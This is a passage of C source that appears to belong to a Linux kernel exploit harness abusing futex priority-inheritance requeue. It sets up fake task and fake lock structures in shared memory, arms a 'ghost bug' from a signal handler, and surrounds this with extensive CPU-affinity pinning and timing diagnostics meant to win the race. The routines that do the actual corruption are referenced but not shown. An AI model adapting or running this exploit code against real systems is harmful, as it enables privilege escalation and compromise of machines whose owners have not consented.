    int role_mask_ready = CPU_ISSET(4, &allowed) &&
                          CPU_ISSET(5, &allowed) &&
                          !CPU_ISSET(6, &allowed);
    int role_wait_last_ret = allowed_ret;
    int role_wait_last_errno = allowed_errno;
    unsigned long long role_wait_last_mask = allowed_bits;
    pr_info("RMG_PI_POST_RECLAIM_ROLE_WAIT_SAMPLE phase=%s "
            "waiter=%d helper=-1 consumer=-1 selected=deferred waited_ms=0 "
            "allowed=%016llx ret=%d errno=%d target=4,5,exclude6\n",
            phase, RMG_PI_ROLE_WAITER_CPU, allowed_bits, allowed_ret,
            allowed_errno);
    rmg_diag_pi_log_role_wait_isolation(0);
    while (!role_mask_ready &&
           post_reclaim_role_waited_ms <
               RMG_DIAG_PI_POST_RECLAIM_ROLE_WAIT_MS) {
      usleep(100000);
      post_reclaim_role_waited_ms += 100;
      CPU_ZERO(&allowed);
      errno = 0;
      allowed_ret = sched_getaffinity(0, sizeof(allowed), &allowed);
      allowed_errno = allowed_ret == 0 ? 0 : errno;
      allowed_bits = allowed_ret == 0
          ? rmg_diag_strict_affinity_mask64(&allowed) : 0;
      if (allowed_ret != role_wait_last_ret ||
          allowed_errno != role_wait_last_errno ||
          allowed_bits != role_wait_last_mask) {
        pr_info("RMG_PI_POST_RECLAIM_ROLE_WAIT_SAMPLE phase=%s "
                "waiter=%d helper=-1 consumer=-1 selected=deferred "
                "waited_ms=%d allowed=%016llx ret=%d errno=%d "
                "target=4,5,exclude6\n",
                phase, RMG_PI_ROLE_WAITER_CPU,
                post_reclaim_role_waited_ms, allowed_bits, allowed_ret,
                allowed_errno);
        rmg_diag_pi_log_role_wait_isolation(post_reclaim_role_waited_ms);
        role_wait_last_ret = allowed_ret;
        role_wait_last_errno = allowed_errno;
        role_wait_last_mask = allowed_bits;
      }
      if (allowed_ret != 0)
        break;
      role_mask_ready = CPU_ISSET(4, &allowed) &&
                        CPU_ISSET(5, &allowed) &&
                        !CPU_ISSET(6, &allowed);
    }
    post_reclaim_role_wait_pass = role_mask_ready;
    pr_info("RMG_PI_POST_RECLAIM_ROLE_WAIT phase=%s waiter=%d "
            "helper=-1 consumer=-1 selected=deferred waited_ms=%d "
            "allowed=%016llx target=4,5,exclude6 pass=%d\n",
            phase, RMG_PI_ROLE_WAITER_CPU, post_reclaim_role_waited_ms,
            allowed_bits, post_reclaim_role_wait_pass);
  }
#endif
  int helper_cpu = RMG_PI_ROLE_HELPER_BASE_CPU;
  int consumer_cpu = RMG_PI_ROLE_CONSUMER_BASE_CPU;
  int big_roles_ready = allowed_ret == 0 && post_reclaim_role_wait_pass &&
      rmg_diag_pi_select_big_roles(&allowed, before_trigger,
                                   &helper_cpu, &consumer_cpu);
  int role_selection_pass = big_roles_ready;
  int exact_pretrigger_guard_enabled = 0;
  int exact_pretrigger_guard_pass = 1;
#if defined(RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_BEFORE_TRIGGER) && \
    RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_BEFORE_TRIGGER
  if (before_trigger) {
    exact_pretrigger_guard_enabled = 1;
    exact_pretrigger_guard_pass = big_roles_ready &&
        helper_cpu == 4 && consumer_cpu == 5;
    if (!exact_pretrigger_guard_pass) {
      pr_warning("RMG_PI_EXACT_PRETRIGGER_ROLE phase=%s helper=%d consumer=%d "
                 "allowed=%016llx valid=0\n",
                 phase, helper_cpu, consumer_cpu,
                 rmg_diag_strict_affinity_mask64(&allowed));
      big_roles_ready = 0;
    }
  }
#endif
#if RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5 && \
    RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5 && \
    RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_WAIT_MS > 0
  int exact_waited_ms = 0;
  while (!big_roles_ready && allowed_ret == 0 &&
         exact_waited_ms < RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_WAIT_MS) {
    usleep(100000);
    exact_waited_ms += 100;
    CPU_ZERO(&allowed);
    errno = 0;
    allowed_ret = sched_getaffinity(0, sizeof(allowed), &allowed);
    allowed_errno = allowed_ret == 0 ? 0 : errno;
    allowed_bits = allowed_ret == 0
        ? rmg_diag_strict_affinity_mask64(&allowed) : 0;
    if (allowed_ret == 0 && CPU_ISSET(4, &allowed) &&
        CPU_ISSET(5, &allowed)) {
      big_roles_ready = rmg_diag_pi_select_big_roles(
          &allowed, before_trigger, &helper_cpu, &consumer_cpu);
      role_selection_pass = big_roles_ready;
    }
  }
  if (exact_waited_ms > 0)
    pr_info("RMG_PI_EXACT_ROLE_WAIT phase=%s waited_ms=%d "
            "allowed=%016llx pass=%d\n",
            phase, exact_waited_ms, allowed_bits, big_roles_ready);
#endif
#if defined(RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_BEFORE_TRIGGER) && \
    RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_BEFORE_TRIGGER
  if (before_trigger && exact_pretrigger_guard_enabled)
    exact_pretrigger_guard_pass = big_roles_ready &&
        helper_cpu == 4 && consumer_cpu == 5;
#endif
#if RMG_DIAG_PI_DYNAMIC_BIG_ROLES || RMG_PI_DYNAMIC_ROLE_PLACEMENT
  if (allowed_ret != 0) {
    helper_cpu = -1;
    consumer_cpu = -1;
  }
#endif

  struct rmg_diag_role_pin_probe probes[] = {
      {waiter_cpu, "preflight_waiter", 0, 0},
#if !RMG_PI_DYNAMIC_ROLE_PLACEMENT
      {RMG_DIAG_COW_OBSERVER_CPU, "preflight_observer", 0, 0},
#endif
      {helper_cpu, "preflight_mprotect_helper", 0, 0},
      {consumer_cpu, "preflight_consumer", 0, 0},
  };
  int roles_allowed = allowed_ret == 0 && big_roles_ready;
  int role_tests_passed = allowed_ret == 0 && big_roles_ready;
  for (size_t i = 0; i < sizeof(probes) / sizeof(probes[0]); i++) {
    int role_allowed = allowed_ret == 0 && probes[i].cpu >= 0 &&
                       probes[i].cpu < CPU_SETSIZE &&
                       CPU_ISSET(probes[i].cpu, &allowed);
    if (!role_allowed) {
      roles_allowed = 0;
      role_tests_passed = 0;
      pr_warning("RMG_PI_CPU_ROLE_PREFLIGHT role=%s cpu=%d allowed=%d\n",
                 probes[i].role, probes[i].cpu, role_allowed);
      continue;
    }

    pthread_t thread;
#if RMG_DIAG_PI_CONTROLLER_TRACE
    if (before_trigger)
      rmg_diag_pi_controller_checkpoint("probe-create-enter", probes[i].role,
                                         (unsigned long long)i,
                                         controller_preflight_start_us, 0, 0);
#endif
    int create_ret = pthread_create(&thread, NULL,
                                    rmg_diag_role_pin_probe_thread,
                                    &probes[i]);
#if RMG_DIAG_PI_CONTROLLER_TRACE
    if (before_trigger)
      rmg_diag_pi_controller_checkpoint("probe-create-return", probes[i].role,
                                         (unsigned long long)i,
                                         controller_preflight_start_us,
                                         create_ret, create_ret);
#endif
    if (create_ret != 0) {
      probes[i].error = create_ret;
      role_tests_passed = 0;
      pr_warning("RMG_PI_CPU_ROLE_PREFLIGHT role=%s cpu=%d "
                 "create_errno=%d\n",
                 probes[i].role, probes[i].cpu, create_ret);
      continue;
    }
#if RMG_DIAG_PI_CONTROLLER_TRACE
    if (before_trigger)
      rmg_diag_pi_controller_checkpoint("probe-join-enter", probes[i].role,
                                         (unsigned long long)i,
                                         controller_preflight_start_us, 0, 0);
#endif
    int join_ret = pthread_join(thread, NULL);
#if RMG_DIAG_PI_CONTROLLER_TRACE
    if (before_trigger)
      rmg_diag_pi_controller_checkpoint("probe-join-return", probes[i].role,
                                         (unsigned long long)i,
                                         controller_preflight_start_us,
                                         join_ret, join_ret);
#endif
    if (join_ret != 0 || !probes[i].verified) {
      if (join_ret != 0)
        probes[i].error = join_ret;
      role_tests_passed = 0;
      pr_warning("RMG_PI_CPU_ROLE_PREFLIGHT role=%s cpu=%d "
                 "verified=%d error=%d join=%d\n",
                 probes[i].role, probes[i].cpu, probes[i].verified,
                 probes[i].error, join_ret);
    }
  }

  errno = 0;
  int restore_ret = sched_setaffinity(0, sizeof(inherited), &inherited);
  int restore_errno = restore_ret == 0 ? 0 : errno;
  errno = 0;
  int restored_ret = sched_getaffinity(0, sizeof(restored), &restored);
  int restored_errno = restored_ret == 0 ? 0 : errno;
  int restored_mask_matches = restore_ret == 0 && restored_ret == 0;
  if (restored_mask_matches) {
    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++) {
      if (CPU_ISSET(cpu, &inherited) != CPU_ISSET(cpu, &restored)) {
        restored_mask_matches = 0;
        break;
      }
    }
  }
  unsigned long long restored_bits = restored_ret == 0
      ? rmg_diag_strict_affinity_mask64(&restored) : 0;
  int selected_roles_in_allowed_mask = allowed_ret == 0;
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  const int restore_role_cpus[] = {
      waiter_cpu, helper_cpu, consumer_cpu,
      RMG_DIAG_COW_OBSERVER_CPU};
  const int restore_role_used[] = {
      1, 1, 1, !RMG_PI_DYNAMIC_ROLE_PLACEMENT};
  for (size_t i = 0;
       i < sizeof(restore_role_cpus) / sizeof(restore_role_cpus[0]); i++) {
    int role_cpu = restore_role_cpus[i];
    if (!restore_role_used[i])
      continue;
    if (role_cpu < 0 || role_cpu >= CPU_SETSIZE ||
        !CPU_ISSET(role_cpu, &allowed)) {
      selected_roles_in_allowed_mask = 0;
      break;
    }
  }
#if defined(RMG_DIAG_PASSIVE_COW_HELPER_CORE) && \
    RMG_DIAG_PASSIVE_COW_HELPER_CORE >= 0
  if (RMG_DIAG_PASSIVE_COW_HELPER_CORE >= CPU_SETSIZE ||
      !CPU_ISSET(RMG_DIAG_PASSIVE_COW_HELPER_CORE, &allowed))
    selected_roles_in_allowed_mask = 0;
#endif
#else
  selected_roles_in_allowed_mask = 0;
#endif
  int restored_mask_subset_allowed = allowed_ret == 0 && restored_ret == 0;
  if (restored_mask_subset_allowed) {
    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++) {
      if (CPU_ISSET(cpu, &restored) && !CPU_ISSET(cpu, &allowed)) {
        restored_mask_subset_allowed = 0;
        break;
      }
    }
  }
  int restored_matches = restored_mask_matches;
#if RMG_DIAG_PI_ALLOW_ROLE_MASK_RESTORE_DRIFT
  restored_matches = restore_ret == 0 && restored_ret == 0 &&
                     restored_mask_subset_allowed &&
                     selected_roles_in_allowed_mask;
  if (restored_matches && !restored_mask_matches) {
    pr_warning("strict PI affinity mask changed inherited=%016llx "
               "restored=%016llx; accepting because selected roles "
               "remain available and the restored mask is a subset of "
               "the widened allowed mask\n",
               inherited_bits, restored_bits);
  }
#endif
  int passed = allowed_ret == 0 && roles_allowed && role_tests_passed &&
               restored_matches;
  int waiter_allowed = allowed_ret == 0 && waiter_cpu >= 0 &&
      waiter_cpu < CPU_SETSIZE && CPU_ISSET(waiter_cpu, &allowed);
  int observer_allowed = allowed_ret == 0 &&
      RMG_DIAG_COW_OBSERVER_CPU >= 0 &&
      RMG_DIAG_COW_OBSERVER_CPU < CPU_SETSIZE &&
      CPU_ISSET(RMG_DIAG_COW_OBSERVER_CPU, &allowed);
  int helper_allowed = allowed_ret == 0 && helper_cpu >= 0 &&
      helper_cpu < CPU_SETSIZE && CPU_ISSET(helper_cpu, &allowed);
  int consumer_allowed = allowed_ret == 0 && consumer_cpu >= 0 &&
      consumer_cpu < CPU_SETSIZE && CPU_ISSET(consumer_cpu, &allowed);
  pr_info("RMG_PI_ROLE_SNAPSHOT phase=%s before_trigger=%d "
          "inherited=%016llx allowed=%016llx allowed_result=%d/%d "
          "waiter_cpu=%d waiter_allowed=%d observer_cpu=%d "
          "observer_used=%d observer_allowed=%d helper_cpu=%d "
          "helper_allowed=%d consumer_cpu=%d consumer_allowed=%d "
          "selector_pass=%d exact_pretrigger_guard=%d/%d "
          "guarded_ready=%d post_reclaim_wait_ms=%d "
          "post_reclaim_wait_pass=%d roles_allowed=%d pin_tests=%d "
          "restore_match=%d pass=%d\n",
          phase, before_trigger, inherited_bits, allowed_bits, allowed_ret,
          allowed_errno, waiter_cpu, waiter_allowed,
          RMG_DIAG_COW_OBSERVER_CPU, !RMG_PI_DYNAMIC_ROLE_PLACEMENT,
          observer_allowed, helper_cpu, helper_allowed, consumer_cpu,
          consumer_allowed, role_selection_pass,
          exact_pretrigger_guard_enabled, exact_pretrigger_guard_pass,
          big_roles_ready, post_reclaim_role_waited_ms,
          post_reclaim_role_wait_pass, roles_allowed, role_tests_passed,
          restored_matches, passed);
  pr_info("RMG_PI_CPU_PREFLIGHT phase=%s inherited=%016llx allowed=%016llx "
          "allowed_errno=%d roles_allowed=%d role_tests=%d "
          "restore=%d/%d verify=%d/%d restored=%016llx "
          "mask_match=%d restored_subset_allowed=%d "
          "roles_in_allowed=%d accepted=%d pass=%d\n",
          phase, inherited_bits, allowed_bits, allowed_errno, roles_allowed,
          role_tests_passed, restore_ret, restore_errno, restored_ret,
          restored_errno, restored_bits, restored_mask_matches,
          restored_mask_subset_allowed, selected_roles_in_allowed_mask,
          restored_matches, passed);
#if RMG_DIAG_PI_CONTROLLER_TRACE
  if (before_trigger)
    rmg_diag_pi_controller_checkpoint("phase-return", "role-preflight", 0,
                                       controller_preflight_start_us,
                                       passed, 0);
#endif
  return passed;
}
#endif
#endif

#if RMG_DIAG_WAITER_CORE >= 0
#if !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER || \
    !defined(RMG_DIAG_COW_CONSUMER_AFFINITY) || \
    !RMG_DIAG_COW_CONSUMER_AFFINITY || \
    !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
    !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
    !RMG_DIAG_UCLAMP_TRIGGER_ONLY
#error "fixed waiter affinity requires guarded PI/uclamp COW tracing"
#endif
#endif
#if RMG_DIAG_CONSUMER_CORE != CONSUMER_CORE && \
    (!defined(RMG_DIAG_COW_CONSUMER_AFFINITY) || \
     !RMG_DIAG_COW_CONSUMER_AFFINITY)
#error "fixed consumer affinity requires the guarded consumer affinity diagnostic"
#endif

#if defined(RMG_DIAG_COW_PARENT_AFFINITY_ONLY) && \
    RMG_DIAG_COW_PARENT_AFFINITY_ONLY
#if !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY || \
    !defined(RMG_DIAG_COW_REQUIRE_CPUS_67) || \
    !RMG_DIAG_COW_REQUIRE_CPUS_67
#error "parent-affinity-only diagnostics require COW-only CPU 6/7 guard mode"
#endif
#endif

/* Shared memory for cross-process waiter32 communication.
 * Layout mirrors waiter32.c's SHM_* offsets. */
#define W32_SHM_STATE         0x000
#define W32_SHM_WAITER_PID    0x004
#define W32_SHM_FUTEX_RET     0x008
#define W32_SHM_SOCK_FD       0x00c
#define W32_SHM_FAKE_TASK     0x010
#define W32_SHM_FAKE_LOCK     0x018
#define W32_SHM_PRIO          0x020
#define W32_SHM_CORE          0x024
#define W32_SHM_OWNER_STARTED 0x028
#define W32_SHM_OWNER_CHAIN   0x02c
#define W32_SHM_F_WAIT        0x100
#define W32_SHM_F_PI_TARGET   0x200
#define W32_SHM_F_PI_CHAIN    0x300
#define W32_SHM_SIZE          0x1000

static volatile uint8_t *w32_shm;
static int w32_shm_fd = -1;
static pid_t w32_pid;
static int w32_stream_pair[2] = {-1, -1};

static inline uint32_t w32_r32(int off) {
    return __atomic_load_n((volatile uint32_t *)(w32_shm + off),
                           __ATOMIC_ACQUIRE);
}
static inline void w32_w32(int off, uint32_t v) {
    __atomic_store_n((volatile uint32_t *)(w32_shm + off), v,
                     __ATOMIC_RELEASE);
}
static inline void w32_w64(int off, uint64_t v) {
    __atomic_store_n((volatile uint32_t *)(w32_shm + off),
                     (uint32_t)(v & 0xffffffff), __ATOMIC_RELEASE);
    __atomic_store_n((volatile uint32_t *)(w32_shm + off + 4),
                     (uint32_t)(v >> 32), __ATOMIC_RELEASE);
}

/* Pointers to the shared-memory futex words (used by owner_thread
 * and the CMP_REQUEUE_PI call in the main thread). */
static uint32_t *w32_f_wait;
static uint32_t *w32_f_pi_target;
static uint32_t *w32_f_pi_chain;

void *sanitize_holder_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  futex_op(&f_pi_sanitize, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&sanitize_ready, 1);
  while (atomic_load(&sanitize_ready) == 1) {
    usleep(5000);
  }
  futex_op(&f_pi_sanitize, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  return NULL;
}

atomic_int route_in_handler;
atomic_int ghost_bug_armed;
#if RMG_DIAG_PI_PRE_CMP_MASK_GATE
static atomic_int route_pre_cmp_abort;
#endif

#if RMG_DIAG_PI_CMP_TIMING_TRACE
static atomic_llong rmg_diag_pi_cmp_return_us;
static atomic_llong rmg_diag_pi_post_snapshot_start_us;
static atomic_llong rmg_diag_pi_post_snapshot_end_us;
static atomic_llong rmg_diag_pi_tgkill_before_us;
static atomic_llong rmg_diag_pi_tgkill_after_us;
static atomic_llong rmg_diag_pi_signal_handler_entry_us;
static atomic_llong rmg_diag_pi_readiness_route_entry_us;
static atomic_llong rmg_diag_pi_readiness_route_exit_us;
static atomic_int rmg_diag_pi_handler_waiter_returned;
static atomic_int rmg_diag_pi_handler_ghost_armed;

static long long rmg_diag_pi_timing_now_us(void) {
  struct timespec ts;
  if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0)
    return 0;
  return (long long)ts.tv_sec * 1000000LL + ts.tv_nsec / 1000LL;
}

static long long rmg_diag_pi_timing_delta(long long end_us,
                                          long long start_us) {
  return end_us > 0 && start_us > 0 ? end_us - start_us : -1;
}

static void rmg_diag_pi_timing_reset(void) {
  atomic_store(&rmg_diag_pi_cmp_return_us, 0);
  atomic_store(&rmg_diag_pi_post_snapshot_start_us, 0);
  atomic_store(&rmg_diag_pi_post_snapshot_end_us, 0);
  atomic_store(&rmg_diag_pi_tgkill_before_us, 0);
  atomic_store(&rmg_diag_pi_tgkill_after_us, 0);
  atomic_store(&rmg_diag_pi_signal_handler_entry_us, 0);
  atomic_store(&rmg_diag_pi_readiness_route_entry_us, 0);
  atomic_store(&rmg_diag_pi_readiness_route_exit_us, 0);
  atomic_store(&rmg_diag_pi_handler_waiter_returned, -1);
  atomic_store(&rmg_diag_pi_handler_ghost_armed, -1);
}

static void rmg_diag_pi_timing_log(void) {
  long long cmp_return_us = atomic_load(&rmg_diag_pi_cmp_return_us);
  long long snapshot_start_us =
      atomic_load(&rmg_diag_pi_post_snapshot_start_us);
  long long snapshot_end_us =
      atomic_load(&rmg_diag_pi_post_snapshot_end_us);
  long long tgkill_before_us = atomic_load(&rmg_diag_pi_tgkill_before_us);
  long long tgkill_after_us = atomic_load(&rmg_diag_pi_tgkill_after_us);
  long long handler_entry_us =
      atomic_load(&rmg_diag_pi_signal_handler_entry_us);
  long long route_entry_us =
      atomic_load(&rmg_diag_pi_readiness_route_entry_us);
  long long route_exit_us =
      atomic_load(&rmg_diag_pi_readiness_route_exit_us);

  pr_info("RMG_PI_TIMING raw cmp_return_us=%lld post_snapshot_start_us=%lld "
          "post_snapshot_end_us=%lld tgkill_before_us=%lld "
          "tgkill_after_us=%lld handler_entry_us=%lld "
          "route_entry_us=%lld route_exit_us=%lld "
          "handler_waiter_returned=%d handler_ghost_armed=%d\n",
          cmp_return_us, snapshot_start_us, snapshot_end_us,
          tgkill_before_us, tgkill_after_us, handler_entry_us,
          route_entry_us, route_exit_us,
          atomic_load(&rmg_diag_pi_handler_waiter_returned),
          atomic_load(&rmg_diag_pi_handler_ghost_armed));
  pr_info("RMG_PI_TIMING delta cmp_to_snapshot_start_us=%lld "
          "snapshot_duration_us=%lld snapshot_end_to_tgkill_us=%lld "
          "cmp_to_tgkill_us=%lld tgkill_call_us=%lld "
          "tgkill_start_to_handler_us=%lld tgkill_return_to_handler_us=%lld "
          "handler_to_route_us=%lld route_duration_us=%lld\n",
          rmg_diag_pi_timing_delta(snapshot_start_us, cmp_return_us),
          rmg_diag_pi_timing_delta(snapshot_end_us, snapshot_start_us),
          rmg_diag_pi_timing_delta(tgkill_before_us, snapshot_end_us),
          rmg_diag_pi_timing_delta(tgkill_before_us, cmp_return_us),
          rmg_diag_pi_timing_delta(tgkill_after_us, tgkill_before_us),
          rmg_diag_pi_timing_delta(handler_entry_us, tgkill_before_us),
          rmg_diag_pi_timing_delta(handler_entry_us, tgkill_after_us),
          rmg_diag_pi_timing_delta(route_entry_us, handler_entry_us),
          rmg_diag_pi_timing_delta(route_exit_us, route_entry_us));
}
#endif

static void noop_signal_handler(int sig) { (void)sig; }

static void ghost_usr1_handler(int sig) {
  (void)sig;
#if RMG_DIAG_PI_CMP_TIMING_TRACE
  atomic_store_explicit(&rmg_diag_pi_signal_handler_entry_us,
                        rmg_diag_pi_timing_now_us(), memory_order_release);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("readiness-signal-handler-entry",
                      (unsigned long long)syscall(SYS_gettid),
                      (unsigned long long)atomic_load(&waiter_tid));
#endif
  int waiter_returned = atomic_load(&waiter_futex_returned);
  int bug_armed = atomic_load(&ghost_bug_armed);
#if RMG_DIAG_PI_CMP_TIMING_TRACE
  atomic_store_explicit(&rmg_diag_pi_handler_waiter_returned,
                        waiter_returned, memory_order_release);
  atomic_store_explicit(&rmg_diag_pi_handler_ghost_armed,
                        bug_armed, memory_order_release);
#endif
  if (waiter_returned)
    return;
  if (!bug_armed)
    return;
  atomic_store(&route_in_handler, 1);
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  atomic_store_explicit(&rmg_diag_pi_lifecycle_handler_enter_us,
                        rmg_diag_pi_lifecycle_now_us(), memory_order_release);
#endif
#if RMG_DIAG_PI_CMP_TIMING_TRACE
  atomic_store_explicit(&rmg_diag_pi_readiness_route_entry_us,
                        rmg_diag_pi_timing_now_us(), memory_order_release);
#endif
  {
    static const char go[] = "[HANDLER] overlay route start\n";
    syscall(SYS_write, 2, go, sizeof(go) - 1);
  }
  if (getenv("READINESS_PAUSE"))
    do_readiness_pause_route();
  else
    do_pselect_fake_lock_route();
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  atomic_store_explicit(&rmg_diag_pi_lifecycle_handler_exit_us,
                        rmg_diag_pi_lifecycle_now_us(), memory_order_release);
#endif
#if RMG_DIAG_PI_CMP_TIMING_TRACE
  atomic_store_explicit(&rmg_diag_pi_readiness_route_exit_us,
                        rmg_diag_pi_timing_now_us(), memory_order_release);
#endif
  {
    static const char done[] = "[HANDLER] overlay route done\n";
    syscall(SYS_write, 2, done, sizeof(done) - 1);
  }
}

void *waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  int selected_core = RMG_PI_ROLE_WAITER_CPU;
  int pin_ok = rmg_diag_pin_exact_cpu(selected_core, "waiter");
  int pin_errno = pin_ok ? 0 : (errno ? errno : EINVAL);
  atomic_store(&route_waiter_core, pin_ok ? selected_core : -1);
  atomic_store(&route_waiter_pin_errno, pin_errno);
  atomic_store_explicit(&route_waiter_pin_ready, 1, memory_order_release);
#if RMG_DIAG_THREAD_AFFINITY_TRACE
  rmg_diag_thread_affinity_snapshot("route_waiter_pin_result", 0,
                                    selected_core, pin_ok ? selected_core : -1,
                                    pin_errno);
#endif
  if (!pin_ok) {
    rmg_diag_record_placement_error(pin_errno);
    return NULL;
  }
#elif RMG_DIAG_PI_WAITER_PIN_EXACT
  int selected_core = atomic_load_explicit(&rmg_diag_pi_exact_waiter_cpu,
                                           memory_order_acquire);
  if (selected_core < 0)
    selected_core = CORE;
  int pin_ok = rmg_diag_pin_exact_cpu(selected_core, "waiter");
  int pin_errno = pin_ok ? 0 : (errno ? errno : EINVAL);
  atomic_store(&route_waiter_core, pin_ok ? selected_core : -1);
  atomic_store(&route_waiter_pin_errno, pin_errno);
  atomic_store_explicit(&route_waiter_pin_ready, 1, memory_order_release);
  if (!pin_ok) {
    rmg_diag_record_placement_error(pin_errno);
    return NULL;
  }
#else
  int requested_core = CORE;
#if RMG_DIAG_WAITER_CORE >= 0
  requested_core = RMG_DIAG_WAITER_CORE;
#endif
  int selected_core = pin_to_core_ex(requested_core, -1);
  atomic_store(&route_waiter_core, selected_core);
#if RMG_DIAG_THREAD_AFFINITY_TRACE
  int pin_errno = selected_core == requested_core ? 0 : EINVAL;
  rmg_diag_thread_affinity_snapshot("route_waiter_pin_result", 0,
                                    requested_core, selected_core, pin_errno);
#endif
#if RMG_DIAG_WAITER_CORE >= 0
  pr_info("RMG_DIAG_WAITER_PIN requested=%d selected=%d sched_cpu=%d\n",
          requested_core, selected_core, sched_getcpu());
#endif
#endif

  sigset_t blocked;
  sigfillset(&blocked);
  sigdelset(&blocked, SIGUSR1);
  sigdelset(&blocked, SIGUSR2);
  pthread_sigmask(SIG_SETMASK, &blocked, NULL);

  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);

  if (futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("waiter lock chain errno=%d\n", errno);
  }

  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) {
    usleep(1000);
  }

  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_sec += ROUTE_WAIT_SECONDS;

  atomic_store(&waiter_waiting, 1);
#if RMG_DIAG_THREAD_AFFINITY_TRACE
  rmg_diag_thread_affinity_snapshot("route_waiter_pre_futex", 0, -1,
                                    atomic_load(&route_waiter_core),
                                    atomic_load(&route_waiter_pin_errno));
#endif
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  long long waiter_futex_enter_us = rmg_diag_pi_lifecycle_now_us();
#endif
#if RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE
  errno = 0;
  long waiter_futex_ret =
      futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
  int waiter_futex_errno = waiter_futex_ret < 0 ? errno : 0;
#elif RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  errno = 0;
  long waiter_futex_ret =
      futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
  int waiter_futex_errno = waiter_futex_ret < 0 ? errno : 0;
#else
  futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
#endif
  atomic_store(&waiter_futex_returned, 1);
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  rmg_diag_pi_lifecycle_event("waiter-futex-return", tid,
                              waiter_futex_enter_us, waiter_futex_ret,
                              waiter_futex_errno);
#endif

  int pre_cmp_abort = 0;
#if RMG_DIAG_PI_PRE_CMP_MASK_GATE
  pre_cmp_abort = atomic_load_explicit(&route_pre_cmp_abort,
                                       memory_order_acquire);
  if (pre_cmp_abort) {
    pr_info("pre-CMP gate abort: waiter returned without entering the "
            "readiness route\n");
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pi-pre-cmp-waiter-aborted", atomic_load(&waiter_tid),
                        sched_getcpu());
#endif
  }
#endif
#if RMG_DIAG_PI_ABORT_ON_EDEADLK
  int pi_cycle_abort = atomic_load_explicit(&route_pi_cycle_abort,
                                             memory_order_acquire);
  if (pi_cycle_abort) {
    pr_info("EDEADLK route abort: skipping readiness overlay after futex wait\n");
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pi-ededlk-readiness-abort", atomic_load(&waiter_tid),
                        sched_getcpu());
#endif
  }
#endif
  if (!pre_cmp_abort
#if RMG_DIAG_PI_ABORT_ON_EDEADLK
      && !pi_cycle_abort
#endif
      && !atomic_load(&route_in_handler)) {
    if (getenv("READINESS_PAUSE"))
      do_readiness_pause_route();
    else
      do_pselect_fake_lock_route();
  }
#if RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE
  int post_cleanup_target_unlock_ok = 0;
  int target_release_needed = atomic_load_explicit(
      &rmg_diag_pi_target_release_needed, memory_order_acquire);
  if (waiter_futex_ret == 0 && target_release_needed) {
    errno = 0;
    long target_unlock_ret =
        futex_op(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    int target_unlock_errno = target_unlock_ret < 0 ? errno : 0;
    post_cleanup_target_unlock_ok =
        target_unlock_ret == 0 && target_unlock_errno == 0;
    pr_info("RMG_PI_POST_CLEANUP_TARGET_UNLOCK tid=%d wait=%ld/%d "
            "release_needed=%d ret=%ld errno=%d pass=%d\n",
            tid, waiter_futex_ret, waiter_futex_errno, target_release_needed,
            target_unlock_ret, target_unlock_errno,
            post_cleanup_target_unlock_ok);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    char target_unlock_detail[144];
    snprintf(target_unlock_detail, sizeof(target_unlock_detail),
             "wait=%ld/%d,release_needed=%d,ret=%ld,errno=%d,pass=%d",
             waiter_futex_ret, waiter_futex_errno, target_release_needed,
             target_unlock_ret, target_unlock_errno,
             post_cleanup_target_unlock_ok);
    rmg_diag_checkpoint_text("pi-post-cleanup-target-unlock", tid,
                             (unsigned long long)target_unlock_ret,
                             target_unlock_detail);
#endif
  } else {
    pr_info("RMG_PI_POST_CLEANUP_TARGET_UNLOCK tid=%d wait=%ld/%d "
            "release_needed=%d ret=skipped pass=0\n",
            tid, waiter_futex_ret, waiter_futex_errno,
            target_release_needed);
